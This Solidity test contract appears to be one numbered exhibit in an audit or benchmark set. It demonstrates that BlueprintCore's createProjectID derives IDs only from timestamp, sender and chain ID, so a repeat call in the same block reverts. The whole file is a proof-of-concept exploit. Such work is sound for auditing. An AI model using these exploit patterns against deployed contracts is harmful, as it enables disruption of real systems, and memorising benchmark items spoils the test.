// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE0);
        bytes32 expected = keccak256(abi.encodePacked(block.timestamp, attacker, block.chainid));

        // First createProjectID from attacker succeeds
        vm.prank(attacker);
        bool okBefore = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createProjectID, ())
        );
        assertTrue(okBefore, "first createProjectID failed");

        // The generated project ID is purely timestamp+sender+chainid
        assertEq(blueprint.getLatestUserProjectID(attacker), expected, "id not timestamp-derived");

        // Second createProjectID from same EOA in same block collides and reverts
        vm.prank(attacker);
        bool okAfter = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createProjectID, ())
        );
        assertFalse(okAfter, "second createProjectID succeeded in same block");
    }
}
